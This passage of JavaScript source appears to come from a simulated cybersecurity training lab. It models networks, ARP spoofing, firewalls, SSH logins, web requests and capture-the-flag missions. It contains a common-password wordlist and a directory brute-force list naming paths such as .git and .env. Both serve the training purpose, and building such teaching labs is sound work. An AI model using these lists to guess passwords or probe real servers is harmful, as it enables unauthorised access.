        this.timers.delete(id);
        if (!this.dead) fn();
      }, ms * this.speed);
      this.timers.add(id);
    }
    async sleep(ms, signal) {
      let left = ms * this.speed;
      do {
        const step = Math.min(left, 200);
        await new Promise((r) => setTimeout(r, step));
        if (!this.paused) left -= step;
        if (signal?.aborted || this.dead) throw new DOMException("interrupted", "AbortError");
      } while (left > 0);
    }
    /* ---- hosts ---- */
    addHost(def2) {
      const h2 = new Host(this, def2);
      this.hosts[h2.name] = h2;
      for (const n of [h2.name, ...def2.dns || []]) this.dns[n] = h2.nics[0].addrs[0].ip;
      this.emit("hosts");
      return h2;
    }
    removeHost(name) {
      const h2 = this.hosts[name];
      if (!h2) return;
      delete this.hosts[name];
      for (const k in this.dns) if (h2.ips.includes(this.dns[k])) delete this.dns[k];
      this.emit("hosts");
    }
    byIp(ip) {
      return Object.values(this.hosts).find((h2) => h2.ips.includes(ip));
    }
    resolve(name, from) {
      if (!name) return null;
      if (name === "localhost") return "127.0.0.1";
      if (isIp(name)) return name;
      const e = from?.fs.read("/etc/hosts").split("\n").map((l2) => l2.trim().split(/\s+/)).find((a) => a.slice(1).includes(name));
      if (e) return e[0];
      if (this.strictDns && from && !this.nameservers(from).some((s2) => this.dnsUp(from, s2))) return null;
      let n = name;
      for (let i = 0; i < 6; i++) {
        const cn = this.zone?.[n]?.find((r) => r[0] === "CNAME");
        if (!cn) break;
        n = cn[1];
      }
      return this.dns[n] || this.zone?.[n]?.find((r) => r[0] === "A")?.[1] || null;
    }
    nameservers(h2) {
      return [...h2.fs.read("/etc/resolv.conf").matchAll(/^\s*nameserver\s+(\S+)/gm)].map((m2) => m2[1]);
    }
    dnsUp(h2, ip) {
      return !this.strictDns || this.reach(h2, ip, 53).state === "open";
    }
    srcIp(h2, dst) {
      return h2.ips.find((i) => net24(i) === net24(dst)) || h2.ips[0];
    }
    routable(a, b) {
      if (!a || !b) return false;
      if (this.routed) {
        const h2 = this.byIp(a);
        if (h2) return a === b || this.trip(h2, b, null).ok;
      }
      return a === b || net24(a) === net24(b) || !!this.routes[net24(a)]?.includes(net24(b));
    }
    /* ---- routed worlds (w.routed = true): packets walk from router to router ---- */
    route(h2, dst) {
      let best = null;
      const take = (r) => {
        if (!best || r.plen > best.plen) best = r;
      };
      const linked = (ip) => {
        for (const n of h2.nics) if (n.up) {
          for (const a of n.addrs) if (cidr(`${ip}/${a.plen}`).net === cidr(`${a.ip}/${a.plen}`).net) return { n, a };
        }
        return null;
      };
      for (const n of h2.nics) if (n.up) {
        for (const a of n.addrs) if (inCidr(dst, `${a.ip}/${a.plen}`)) take({ plen: a.plen, via: null, dev: n.dev, src: a.ip, seg: n.seg });
      }
      for (const r of h2.rt) if (inCidr(dst, r.dst)) {
        const l2 = r.via ? linked(r.via) : null;
        if (l2) take({ plen: cidr(r.dst).plen, via: r.via, dev: l2.n.dev, src: l2.a.ip, seg: l2.n.seg });
      }
      return best;
    }
    nicOn(ip, seg) {
      for (const h2 of Object.values(this.hosts)) if (!h2.down) {
        for (const n of h2.nics) if (n.up && n.seg === seg && n.addrs.some((a) => a.ip === ip)) return { h: h2, n };
      }
      return null;
    }
    byMac(mac, seg) {
      for (const h2 of Object.values(this.hosts)) if (!h2.down) {
        for (const n of h2.nics) if (n.up && n.seg === seg && n.mac === mac) return { h: h2, n };
      }
      return null;
    }
    /* which card answers for this next hop? ARP spoofing changes the answer. */
    neighbour(h2, ip, seg) {
      const e = h2.arp[ip];
      if (e?.perm) return this.byMac(e.mac, seg);
      const real = this.nicOn(ip, seg), s2 = this.spoof;
      if (s2 && s2.seg === seg && s2.ips.includes(ip) && this.hosts[s2.by] && !this.hosts[s2.by].down && !this.hosts[s2.by].isolated && h2.name !== s2.by) return { h: this.hosts[s2.by], n: this.hosts[s2.by].nics.find((n) => n.seg === seg) };
      return real;
    }
    walk(from, dst, port, reply) {
      const hops = [];
      let cur = from, src = null;
      if (from.ips.includes(dst)) return { ok: true, hops, src: dst, host: from };
      for (let i = 0; i < 30; i++) {
        const r = this.route(cur, dst);
        if (!r) return { ok: false, why: "noroute", at: cur, hops, src };
        src ??= r.src;
        const nh = r.via || dst, m2 = this.neighbour(cur, nh, r.seg);
        if (!cur.arp[nh]?.perm) cur.arp[nh] = { mac: m2?.n.mac || null, dev: r.dev };
        if (!m2) return { ok: false, why: "hostdown", at: cur, hops, src };
        const n = m2.h;
        hops.push({ host: n, ip: n.ips.includes(nh) ? nh : m2.n.addrs[0]?.ip });
        if (n.ips.includes(dst)) return { ok: true, hops, src, host: n };
        if (!n.forward || n.isolated) return { ok: false, why: "noforward", at: n, hops, src };
        if (!reply && port != null && !n.forwards(src, dst, port)) return { ok: false, why: "filtered", at: n, hops, src };
        cur = n;
      }
      return { ok: false, why: "loop", at: cur, hops, src };
    }
    /* there and back again: an answer needs a route home too */
    trip(from, dst, port) {
      const p = this.walk(from, dst, port);
      if (!p.ok || p.host === from) return p;
      if (p.host.isolated || from.isolated) return { ...p, ok: false, why: "isolated" };
      const b = this.walk(p.host, p.src, port, true);
      return b.ok ? p : { ...p, ok: false, why: "noreturn", at: b.at, back: b };
    }
    learn(h2, ip) {
      if (this.routed) {
        this.walk(h2, ip, null);
        return;
      }
      const near = h2.ips.some((i) => net24(i) === net24(ip));
      const o = near && this.byIp(ip);
      if (o) h2.arp[ip] ??= { mac: o.nics.find((n) => n.addrs.some((a) => a.ip === ip))?.mac, dev: "eth0" };
    }
    /* reach(), with the packets it would put on the wire */
    knock(from, dst, port) {
      const r = this.reach(from, dst, port);
      if (r.src === "127.0.0.1" || !r.src || r.state === "unreachable") return r;
      const sport2 = rand(4e4, 6e4), seq = rand(1e5, 9e8), C = { src: r.src, dst, sport: sport2, dport: port, proto: "TCP" }, S = { src: dst, dst: r.src, sport: port, dport: sport2, proto: "TCP" };
      this.pkt({ ...C, flags: "S", seq });
      if (r.state === "open") {
        this.pkt({ ...S, flags: "S.", seq: seq + 5077, ack: seq + 1 });
        this.pkt({ ...C, flags: ".", ack: 1 });
      } else if (r.state === "closed") this.pkt({ ...S, flags: "R.", ack: seq + 1 });
      else {
        this.pkt({ ...C, flags: "S", seq });
        this.pkt({ ...C, flags: "S", seq });
      }
      return { ...r, sport: sport2 };
    }
    /* from: Host or raw IP string */
    reach(from, dst, port) {
      let src = typeof from === "string" ? from : null;
      if (dst === "127.0.0.1" && !src) {
        const s3 = from.svcOn(port);
        return { state: s3 ? "open" : "closed", host: from, svc: s3, src: "127.0.0.1" };
      }
      const h2 = this.byIp(dst);
      if (this.routed && typeof from !== "string") {
        if (h2 === from) {
          const s4 = h2.svcOn(port);
          return { state: s4 ? "open" : "closed", host: h2, svc: s4, src: dst };
        }
        const t2 = this.trip(from, dst, port);
        if (!t2.ok) return { state: t2.why === "filtered" ? "filtered" : "unreachable", host: t2.why === "filtered" ? h2 : null, src: t2.src };
        if (!h2.fwAllows(t2.src, port)) return { state: "filtered", host: h2, src: t2.src };
        const s3 = h2.svcOn(port);
        return { state: s3 && s3.bind !== "127.0.0.1" ? "open" : "closed", host: h2, svc: s3, src: t2.src };
      }
      if (!src) src = from.ips.find((i) => this.routable(i, dst));
      if (!h2 || h2.down || !src || !this.routable(src, dst) || from.isolated) return { state: "unreachable", host: null, src };
      if (h2 === from) {
        const s3 = h2.svcOn(port);
        return { state: s3 ? "open" : "closed", host: h2, svc: s3, src };
      }
      if (!h2.fwAllows(src, port)) return { state: "filtered", host: h2, src };
      const s2 = h2.svcOn(port);
      return { state: s2 && s2.bind !== "127.0.0.1" ? "open" : "closed", host: h2, svc: s2, src };
    }
    /* ---- telemetry ---- */
    log(host, src, msg, meta = {}) {
      const t2 = meta.t || Date.now();
      const file2 = { auth: "/var/log/auth.log", web: "/var/log/nginx/access.log", fw: "/var/log/ufw.log", sys: "/var/log/syslog", proc: "/var/log/audit.log", mail: "/var/log/mail.log" }[src] || "/var/log/syslog";
      const line = src === "web" ? msg : `${syslogDate(t2)} ${host.name} ${msg}`;
      host.fs.append(file2, line + "\n");
      const ev = { id: ++this.evid, t: t2, host: host.name, source: src, msg, sev: "info", ...meta };
      this.events.push(ev);
      if (this.events.length > 6e3) this.events.splice(0, 1e3);
      this.emit("log", { ev });
      return ev;
    }
    pkt(p) {
      this.packets.push({ no: ++this.seq, t: Date.now(), ...p });
      if (this.packets.length > 3e3) this.packets.shift();
      this.emit("pkt");
    }
    /* ---- http ---- */
    async http(from, { url: url2, method = "GET", headers = {}, body = "", cookies = {} }) {
      let u;
      try {
        u = new URL(/^\w+:\/\//.test(url2) ? url2 : "http://" + url2);
      } catch {
        return { status: 0, err: `Could not parse the address: ${url2}` };
      }
      const srcH = typeof from === "string" ? null : from;
      const ip = this.resolve(u.hostname, srcH);
      if (!ip) return { status: 0, err: `Could not resolve host: ${u.hostname}` };
      const port = +u.port || (u.protocol === "https:" ? 443 : 80);
      const r = this.reach(from, ip, port);
      const lsn = this.listeners.get(`${ip}:${port}`);
      if (lsn?.http) {
        const q = u.pathname + u.search;
        lsn.http({ method, path: q, from: r.src, headers, body });
        this.emit("exfil", { url: url2, path: q });
        return { status: 200, headers: {}, body: "ok" };
      }
      if (r.state === "unreachable") return { status: 0, err: `Failed to connect to ${u.hostname} port ${port}: No route to host` };
      if (r.state === "filtered") return { status: 0, err: `Failed to connect to ${u.hostname} port ${port}: Connection timed out` };
      if (r.state === "closed") return { status: 0, err: `Failed to connect to ${u.hostname} port ${port}: Connection refused` };
      const sport2 = this.knock(from, ip, port).sport || rand(4e4, 6e4);
      if (!r.svc.site) return { status: 0, err: `Received non-HTTP response from ${u.hostname}:${port}` };
      const form2 = Object.fromEntries(new URLSearchParams(body));
      const req = { method, url: u, path: decodeURIComponent(u.pathname), q: Object.fromEntries(u.searchParams), form: form2, headers, cookies, ip: r.src, tls: u.protocol === "https:" };
      if (!req.tls) {
        const head = `${method} ${u.pathname + u.search} HTTP/1.1\r
Host: ${u.host}\r
` + Object.entries(headers).map(([k, v]) => `${k}: ${v}\r
`).join("") + (Object.keys(cookies).length ? `Cookie: ${Object.entries(cookies).map((x) => x.join("=")).join("; ")}\r
` : "") + "\r\n" + body;
        this.pkt({ src: r.src, dst: ip, proto: "HTTP", flags: "P.", sport: sport2, dport: port, info: `${method} ${u.pathname + u.search} HTTP/1.1`, data: head });
      } else this.pkt({ src: r.src, dst: ip, proto: "TLSv1.3", flags: "P.", sport: sport2, dport: port, info: "Application Data", data: Array.from({ length: 90 }, () => String.fromCharCode(rand(33, 250))).join("") });
      let res;
      try {
        res = await r.svc.site.handle(req, r.host);
      } catch (e) {
        res = { status: 500, body: `<h1>500 Internal Server Error</h1><pre>${e.message}</pre>` };
      }
      res = { status: 200, headers: {}, ...res };
      res.headers = { Server: `${r.svc.product.toLowerCase()}/${r.svc.version}`, "Content-Type": "text/html", ...res.headers };
      const ua = headers["User-Agent"] || "Mozilla/5.0 (X11; Linux x86_64) Firefox/140.0";
      this.log(r.host, "web", `${r.src} - - [${clfDate(Date.now())}] "${method} ${u.pathname + u.search} HTTP/1.1" ${res.status} ${String(res.body || "").length} "-" "${ua}"`, { ip: r.src, path: u.pathname + u.search, status: res.status, ua, method, body, type: "http" });
      if (!req.tls) this.pkt({ src: ip, dst: r.src, proto: "HTTP", flags: "P.", sport: port, dport: sport2, info: `HTTP/1.1 ${res.status}`, data: `HTTP/1.1 ${res.status}\r
` + Object.entries(res.headers).map(([k, v]) => `${k}: ${v}\r
`).join("") + "\r\n" + String(res.body || "").slice(0, 1500) });
      this.emit("http", { req, res, from: srcH?.name || from, host: r.host.name });
      return res;
    }
    /* run one command on a host without a terminal, returning its output */
    async run(host, user, line, extra = {}) {
      const sh = new Shell(this, host, user, { quiet: true, ...extra });
      let out = "";
      const code3 = await sh.exec(line, { out: (s2) => out += s2, prompt: async () => null, signal: extra.signal });
      return { out, code: code3 };
    }
  };
  var SHELLS = "/bin/bash";
  var Host = class {
    constructor(w, d) {
      Object.assign(this, { w, name: d.name, ips: d.ips || [d.ip], os: d.os || "Debian GNU/Linux 12", role: d.role || "", kind: d.kind || "server", fw: { on: false, def: "allow", rules: [], bans: /* @__PURE__ */ new Set(), froutes: [], rdef: "deny" }, procs: [], svc: {}, fails: {}, sessions: [], pid: 1200, conns: [], arp: {}, rt: [], forward: !!d.forward });
      const each = (v, k) => Array.isArray(v) ? v[k] : v;
      this.nics = this.ips.map((ip, k) => ({ dev: "eth" + k, mac: macOf(`${d.name}-${k}`), up: !(d.nicDown || []).includes(k), seg: each(d.seg, k) || net24(ip), addrs: [{ ip, plen: each(d.plen, k) || 24 }] }));
      this.syncNics();
      if (d.gw) this.rt.push({ dst: "0.0.0.0/0", via: d.gw, dev: "eth0" });
      for (const [dst, via] of Object.entries(d.rt || {})) this.rt.push({ dst, via, dev: "eth0" });
      if (this.nics.length > 1) for (const r of this.rt) r.dev = this.nics.find((n) => n.addrs.some((a) => inCidr(r.via, `${a.ip}/${a.plen}`)))?.dev || r.dev;
      this.fs = new FS(Date.now() - 864e5 * 9);
      const fs = this.fs;
      for (const x of ["/bin", "/sbin", "/etc", "/home", "/opt", "/srv", "/usr/bin", "/usr/share", "/var/log/nginx", "/var/www", "/var/spool/cron", "/proc"]) fs.mkdirp(x);
      fs.mkdirp("/tmp").mode = 1023;
      fs.mkdirp("/root").mode = 448;
      this.users = {};
      this.addUser("root", { uid: 0, home: "/root", pass: d.rootPass || null });
      this.addUser("www-data", { uid: 33, home: "/var/www", shell: "/usr/sbin/nologin" });
      for (const [n, o] of Object.entries(d.users || {})) this.addUser(n, o);
      for (const b of [...BASE_BIN, ...d.attacker ? OFFENSIVE_BIN : [], ...d.bin || []]) fs.put("/usr/bin/" + b, `\x7FELF ${b}`, { mode: 493 });
      fs.put("/bin/bash", "\x7FELF bash", { mode: 493 });
      fs.put("/bin/sh", "\x7FELF sh", { mode: 493 });
      for (const b of ["sudo", "passwd", "su"]) fs.get("/usr/bin/" + b).mode = 2541;
      fs.put("/etc/hostname", this.name + "\n");
      fs.put("/etc/hosts", `127.0.0.1 localhost
${d.ips?.[0] || d.ip} ${this.name}
`);
      fs.put("/etc/resolv.conf", `# DNS servers this machine asks
nameserver ${d.ns || "10.10.10.2"}
`);
      fs.put("/etc/os-release", `PRETTY_NAME="${this.os}"
ID=${/Arch/.test(this.os) ? "arch" : "debian"}
`);
      fs.put("/etc/sudoers", `root ALL=(ALL:ALL) ALL
%sudo ALL=(ALL:ALL) ALL
${(d.sudoers || []).join("\n")}
`, { mode: 288 });
      fs.put("/etc/crontab", "# m h dom mon dow user command\n17 * * * * root cd / && run-parts /etc/cron.hourly\n");
      fs.mkdirp("/etc/cron.d");
      for (const f2 of ["auth.log", "syslog", "ufw.log", "audit.log"]) fs.put("/var/log/" + f2, "", { mode: 416, group: "adm" });
      fs.put("/var/log/nginx/access.log", "", { mode: 416, group: "adm" });
      this.proc("root", "/sbin/init", { pid: 1 });
      this.proc("root", "/lib/systemd/systemd-journald", { pid: 312 });
      this.proc("root", "/usr/sbin/cron -f", { pid: 540 });
      for (const s2 of d.services || []) this.addSvc(s2);
      for (const [p, v] of Object.entries(d.files || {})) {
        if (typeof v === "string") fs.put(p, v);
        else {
          const { c: c3, ...o } = v;
          fs.put(p, c3, o);
        }
      }
      this.syncUsers();
    }
    addUser(n, o = {}) {
      const uid2 = o.uid ?? 1e3 + Object.keys(this.users).length - 2;
      const u = this.users[n] = { name: n, uid: uid2, home: o.home || "/home/" + n, shell: o.shell || SHELLS, pass: o.pass ?? null, groups: [n, ...o.groups || []], locked: !!o.locked, gecos: o.gecos || "" };
      if (!this.fs.get(u.home)) {
        this.fs.mkdirp(u.home);
        Object.assign(this.fs.get(u.home), { owner: n, group: n, mode: n === "root" ? 448 : 488 });
      }
      if (o.keys) {
        this.fs.mkdirp(u.home + "/.ssh", { owner: n, group: n, mode: 448 });
        this.fs.put(u.home + "/.ssh/authorized_keys", o.keys.map((k) => `ssh-ed25519 ${k}`).join("\n") + "\n", { owner: n, mode: 384 });
      }
      this.syncUsers();
      return u;
    }
    syncUsers() {
      const us = Object.values(this.users);
      this.fs.put("/etc/passwd", us.map((u) => `${u.name}:x:${u.uid}:${u.uid}:${u.gecos}:${u.home}:${u.shell}`).join("\n") + "\n", { mode: 420 });
      this.fs.put("/etc/shadow", us.map((u) => {
        const s2 = md52(this.name + u.name).slice(0, 8);
        return `${u.name}:${u.locked ? "!" : ""}${u.pass ? `$sim$${s2}$${sha2562(s2 + u.pass)}` : "*"}:20440:0:99999:7:::`;
      }).join("\n") + "\n", { mode: 416, group: "shadow" });
    }
    proc(user, cmd, o = {}) {
      const p = { pid: o.pid ?? (this.pid += rand(3, 40)), user, cmd, cpu: o.cpu ?? 0, mem: o.mem ?? +(Math.random() * 1.4).toFixed(1), start: Date.now(), ...o };
      this.procs.push(p);
      return p;
    }
    kill(pid) {
      const i = this.procs.findIndex((p3) => p3.pid === pid);
      if (i < 0) return false;
      const [p] = this.procs.splice(i, 1);
      this.conns = this.conns.filter((x) => x.pid !== pid);
      p.onKill?.();
      this.w.emit("kill", { host: this.name, proc: p });
      return true;
    }
    addSvc(s2) {
      const v = this.svc[s2.name] = { product: s2.name, version: "1.0", active: true, enabled: true, user: "root", bind: "0.0.0.0", ...s2 };
      if (s2.name === "ssh") {
        v.port ??= 22;
        v.product = "OpenSSH";
        v.version = s2.version || "9.2p1";
        v.cmd = "/usr/sbin/sshd -D";
        if (!this.fs.get("/etc/ssh/sshd_config")) this.fs.put("/etc/ssh/sshd_config", `# OpenSSH server settings
Port 22
PermitRootLogin ${s2.root ?? "yes"}
PasswordAuthentication ${s2.passwords ?? "yes"}
PubkeyAuthentication yes
MaxAuthTries 6
`);
      }
      if (s2.name === "nginx") {
        v.port ??= 80;
        v.product = "nginx";
        v.version = s2.version || "1.22.1";
        v.user = "www-data";
        v.cmd = "nginx: worker process";
      }
      if (v.active) this.startSvc(s2.name);
      return v;
    }
    startSvc(n) {
      const v = this.svc[n];
      if (!v) return false;
      this.stopSvc(n);
      v.active = true;
      v.pid = this.proc(v.user, v.cmd || v.product, {}).pid;
      if (n === "ssh") this.sshConf = this.parseConf("/etc/ssh/sshd_config");
      v.site?.reload?.(this);
      this.w.emit("svc", { host: this.name, name: n, active: true });
      return true;
    }
    stopSvc(n) {
      const v = this.svc[n];
      if (!v) return false;
      if (v.pid) this.procs = this.procs.filter((p) => p.pid !== v.pid);
      v.active = false;
      v.pid = null;
      this.w.emit("svc", { host: this.name, name: n, active: false });
      return true;
    }
    parseConf(p) {
      const o = {};
      for (const l2 of this.fs.read(p).split("\n")) {
        const m2 = l2.trim().match(/^([\w.]+)\s*[=\s]\s*(.+)$/);
        if (m2 && !l2.trim().startsWith("#")) o[m2[1].toLowerCase()] ??= m2[2].trim().toLowerCase();
      }
      return o;
    }
    syncNics() {
      this.ips = this.nics.filter((n) => n.up).flatMap((n) => n.addrs.map((a) => a.ip));
    }
    /* a router's forwarding rules (ufw route ...). Like ufw, ping is let through. */
    forwards(src, dst, port) {
      if (!this.fw.on || port === "icmp") return true;
      for (const r of this.fw.froutes) if (inCidr(src, r.from) && inCidr(dst, r.to) && (r.port === "any" || +r.port === +port)) return r.act === "allow";
      return this.fw.rdef === "allow";
    }
    svcOn(port) {
      return Object.values(this.svc).find((s2) => s2.active && s2.port === +port);
    }
    /* firewall: first matching rule wins, exactly like ufw */
    fwAllows(src, port) {
      if (this.isolated && src !== "10.10.20.5") return false;
      if (this.fw.bans.has(src)) return false;
      if (!this.fw.on) return true;
      for (const r of this.fw.rules) if (inCidr(src, r.from) && (r.port === "any" || +r.port === +port)) {
        return r.act !== "deny" && r.act !== "reject";
      }
      return this.fw.def === "allow";
    }
    /* ssh authentication with real-looking logs */
    sshAuth(name, { pass, key } = {}, src) {
      const c3 = this.sshConf || {}, u = this.users[name], port = rand(32e3, 6e4), id = rand(2e3, 9e3);
      const fail = (reason) => {
        if (reason !== "method") {
          this.w.log(this, "auth", `sshd[${id}]: Failed password for ${u ? "" : "invalid user "}${name} from ${src} port ${port} ssh2`, { ip: src, user: name, type: "ssh_fail", sev: "low" });
          const f2 = this.fails[src] = (this.fails[src] || []).filter((t2) => Date.now() - t2 < 6e5);
          f2.push(Date.now());
          if (this.svc.fail2ban?.active && f2.length >= (+this.parseConf("/etc/fail2ban/jail.local").maxretry || 5) && !this.fw.bans.has(src)) {
            this.fw.bans.add(src);
            this.w.log(this, "sys", `fail2ban.actions: NOTICE [sshd] Ban ${src}`, { ip: src, type: "ban", sev: "low" });
            this.w.emit("fw", { host: this.name });
          }
        }
        return { ok: false, reason };
      };
      if (name === "root" && c3.permitrootlogin === "no") return fail("denied");
      if (key) {
        const ak = u && this.fs.read(u.home + "/.ssh/authorized_keys");
        if (!u || u.nologin || !ak || !ak.includes(key) || c3.pubkeyauthentication === "no") return { ok: false, reason: "key" };
      } else {
        if (c3.passwordauthentication === "no") return fail("method");
        if (!u || u.locked || !u.pass || u.pass !== pass || name === "root" && c3.permitrootlogin === "prohibit-password") return fail("password");
      }
      this.w.log(this, "auth", `sshd[${id}]: Accepted ${key ? "publickey" : "password"} for ${name} from ${src} port ${port} ssh2`, { ip: src, user: name, type: "ssh_ok", sev: "info" });
      this.w.log(this, "auth", `sshd[${id}]: pam_unix(sshd:session): session opened for user ${name}`, { ip: src, user: name, type: "session" });
      const p = this.proc(name, `sshd: ${name}@pts/${this.sessions.length}`, { src });
      this.conns.push({ pid: p.pid, local: `${this.ips[0]}:22`, peer: `${src}:${port}`, prog: "sshd" });
      this.sessions.push({ user: name, src, t: Date.now(), pid: p.pid });
      this.w.emit("login", { host: this.name, user: name, src, how: key ? "key" : "password" });
      return { ok: true, pid: p.pid };
    }
  };

  // src/engine/kit.js
  var YEARS = ["2024", "2025", "2026"];
  var NOUN = "summer winter autumn spring dragon monkey shadow football sunshine princess master welcome charlie freedom whatever trustno hunter ranger buster killer pepper ginger cookie banana orange purple silver golden diamond phoenix tiger falcon eagle panda rabbit turtle dolphin mustang ferrari yamaha guitar soccer hockey tennis baseball coffee chocolate butterfly rainbow flower garden mountain river ocean island forest thunder lightning blizzard volcano rocket galaxy pirate wizard knight castle".split(" ");
  var WORDS2 = ["123456", "password", "12345678", "qwerty", "123456789", "letmein", "admin", "iloveyou", "abc123", "password1", ...NOUN.flatMap((n) => [n, n + "1", n + "123", ...YEARS.map((y) => n + y)])];
  var DIRS = "images css js img assets static uploads files login logout search products reviews about contact blog api v1 test dev old new tmp backup backups admin administrator config private secret docs download invoice robots.txt .git .env server-status phpmyadmin cgi-bin status health".split(" ");
  var strong = () => `${pick(["Copper", "Velvet", "Quartz", "Maple", "Harbor"])}-${pick(["otter", "lantern", "anvil", "comet", "thistle"])}-${rand(100, 999)}-${pick(["kite", "moss", "drum", "fern"])}`;
  var weak = () => pick(WORDS2.slice(30));
  var mkFlag = () => `FLAG{${Array.from({ length: 12 }, () => "0123456789abcdef"[rand(0, 15)]).join("")}}`;
  function newWorld(o) {
    const w = new World(o);
    w.data.words = new Set(WORDS2);
    return w;
  }
  function attacker(w, x = {}) {
    return w.addHost({
      name: "tayri",
      ip: "10.10.14.5",
      os: "TAyriBox workstation (Arch-style)",
      role: "Your machine",
      kind: "you",
      attacker: true,
      users: { learner: { pass: "learner", groups: ["sudo", "adm"] } },
      sudoers: ["learner ALL=(ALL) NOPASSWD: ALL"],
      ...x,
      files: { "/usr/share/wordlists/common.txt": WORDS2.join("\n") + "\n", "/usr/share/wordlists/dirs.txt": DIRS.join("\n") + "\n", "/home/learner/.ssh/id_ed25519": { c: "-----BEGIN OPENSSH PRIVATE KEY-----\nKEY-learner\n-----END OPENSSH PRIVATE KEY-----\n", owner: "learner", mode: 384 }, "/home/learner/README.txt": { c: "This is your lab machine. Everything you can reach from here is simulated.\nWordlists: /usr/share/wordlists\n", owner: "learner" }, ...x.files || {} }
    });
  }
  var SOC_KEY = "KEY-soc";
  function soc(w, x = {}) {
    const h2 = w.addHost({
      name: "soc",
      ip: "10.10.20.5",
      ips: ["10.10.20.5", "10.10.10.5"],
      role: "Your defense console",
      kind: "you",
      os: "TAyriBox SOC (Arch-style)",
      users: { analyst: { pass: "analyst", groups: ["sudo", "adm"] } },
      sudoers: ["analyst ALL=(ALL) NOPASSWD: ALL"],
      bin: ["isolate", "nmap", "hashid", "john", "whois", "submit"],
      ...x,
      files: { "/usr/share/wordlists/common.txt": WORDS2.join("\n") + "\n", "/home/analyst/.ssh/id_ed25519": { c: `-----BEGIN OPENSSH PRIVATE KEY-----
${SOC_KEY}
-----END OPENSSH PRIVATE KEY-----
`, owner: "analyst", mode: 384 }, ...x.files || {} }
    });
    return h2;
  }
  var opsUser = { ops: { keys: [SOC_KEY], groups: ["sudo", "adm"], gecos: "Operations" } };
  var opsSudo = ["ops ALL=(ALL) NOPASSWD: ALL"];
  function shopHost(w, o = {}) {
    const site = new ShopSite(o.site);
    const h2 = w.addHost({ name: o.name || "web01", ips: o.ips || ["10.10.10.20"], dns: o.dns || ["shop.tayri.lab"], role: "Web shop", os: "Debian GNU/Linux 12", users: { ...o.users || {} }, sudoers: o.sudoers, services: [{ name: "ssh", ...o.ssh || {} }, { name: "nginx", site }, ...o.services || []], bin: o.bin, files: { ...ShopSite.files(o.conf), ...o.files || {} } });
    h2.site = site;
    site.reload(h2);
    return h2;
  }
  function detectors(w) {
    w.rules = STOCK_RULES.map((r) => ({ ...r }));
    w.detector = new Detector(w);
  }
  var CUSTOMERS = ["198.51.100.14", "198.51.100.27", "198.51.100.63", "198.51.100.88"];
  function customers(w, url2 = "http://shop.tayri.lab", ms = 2600) {
    w.data.uptime = { ok: 0, bad: 0 };
    const P = ["/", "/products?category=bags", "/products?category=camp", "/reviews", "/search?q=rope", "/download?file=stove.txt"];
    return w.every(ms, async () => {
      const r = await w.http(pick(CUSTOMERS), { url: url2 + pick(P) });
      r.status && r.status < 500 ? w.data.uptime.ok++ : w.data.uptime.bad++;
      w.emit("uptime");
    });
  }
  function cron(w, h2, ms = 12e3) {
    return w.every(ms, async () => {
      for (const f2 of [...h2.fs.list("/etc/cron.d").map((n) => "/etc/cron.d/" + n), ...h2.fs.list("/var/spool/cron").map((n) => "/var/spool/cron/" + n)]) for (const l2 of h2.fs.read(f2).split("\n")) {
        const sys = f2.startsWith("/etc");
        const m2 = l2.match(sys ? /^\S+ \S+ \S+ \S+ \S+ (\S+) (.+)$/ : /^\S+ \S+ \S+ \S+ \S+ (.+)$/);
        if (!m2 || l2[0] === "#") continue;
        const u = sys ? m2[1] : f2.split("/").pop(), cmd = sys ? m2[2] : m2[1];
        if (h2.users[u]) {
          await w.run(h2, u, cmd);
          w.log(h2, "sys", `CRON[${rand(3e3, 9e3)}]: (${u}) CMD (${cmd})`, { user: u, type: "cron" });
          w.emit("cron", { host: h2.name, user: u, cmd });
        }
      }
    });
  }

  // src/ui/session.js
  var Session = class {
    constructor({ w, mission, entry, targets = [], flags = [], kind }) {
      this.level = this.easiest = getLevel();
      this.w = w;
      this.mission = mission;
      this.entry = entry;
      this.kind = kind;
      this.targets = targets.length ? targets : mission?._flag ? [{ name: mission.title, flag: mission._flag }] : [];
      this.validFlags = /* @__PURE__ */ new Set([...flags, ...mission?._flag ? [mission._flag] : [], ...this.targets.map((t2) => t2.flag)]);
      this.flagsFound = /* @__PURE__ */ new Set();
      this.terms = [];
      this.progress = mission ? new Progress(w) : null;
      this._won = false;
      this._handlers = [];
      this._offFlag = w.on((e) => {
        if (e.type === "flag" && !e.handled) {
          e.handled = true;
        }
      });
      this.wireSubmit();
    }
    wireSubmit() {
      const self = this;
      COMMANDS.submit.run = (x) => {
        const v = (x.args[0] || "").trim();
        if (!v) {
          x.err("usage: submit FLAG{...}\n");
          return 1;
        }
        const ok2 = self.validFlags.has(v);
        const dup = self.flagsFound.has(v);
        if (ok2) self.flagsFound.add(v);
        x.w.emit("flag", { v, ok: ok2, dup });
        x.out((ok2 ? "\x1B[32m" : "\x1B[31m") + (ok2 ? dup ? "Already captured \u2014 nice." : "Correct! Flag accepted." : "That is not a valid flag for this lab.") + "\x1B[0m\n");
        self.onFlag?.(v, ok2);
        return ok2 ? 0 : 1;
      };
    }
    stepDone(i) {
      if (!this.mission) return false;
      try {
        return !!this.mission.steps[i].check(this.progress);
      } catch {
        return false;
      }
    }
    setLevel(id) {
      this.level = id;
      setLevel(id);
      if (rank(id) < rank(this.easiest)) this.easiest = id;
    }
    win() {
      if (this._won) return;
      this._won = true;
      this.onWin?.();
    }
    dispose() {
      this._offFlag?.();
      this.progress?.dispose();
      this.w.dispose();
    }
  };

  // src/missions/helpers.js
  var flagFor = (slug) => `FLAG{${slug}-${Array.from({ length: 6 }, () => "0123456789abcdef"[rand(0, 15)]).join("")}}`;
  var mine = (c3, o = {}) => ({ c: c3, owner: "learner", ...o });
  var rootOnly = (c3) => ({ c: c3, owner: "root", mode: 384 });
  var START = { entry: { host: "tayri", user: "learner" } };
  var submitStep = (text, hint) => ({ do: text, hint, check: (p) => p.flags.size > 0 });

  // src/missions/packs/foundations.js
  var FOUNDATIONS = [{
    id: "term-perms",
    track: "Foundations",
    level: 1,
    time: 12,
    title: "Decide who can read a file",
    brief: `Every file on Linux has an **owner** and a set of **permissions**. \`ls -l\` shows them as letters:

\`-rw-r-----\` reads in groups of three: the owner may read and write (\`rw-\`), the group may read (\`r--\`), and everybody else gets nothing (\`---\`).

**chmod** changes them. Each group is a number: read is 4, write is 2, run is 1, and you add them up. So \`600\` means the owner can read and write and nobody else can do anything.

A colleague copied a login key onto your machine and got the permissions wrong. Put that right, then use the key to log in to **files01** as the user **backup**.`,
    build(w) {
      const flag = this._flag = flagFor("permissions");
      this._open = pick(["payroll.csv", "rota.txt", "suppliers.txt"]);
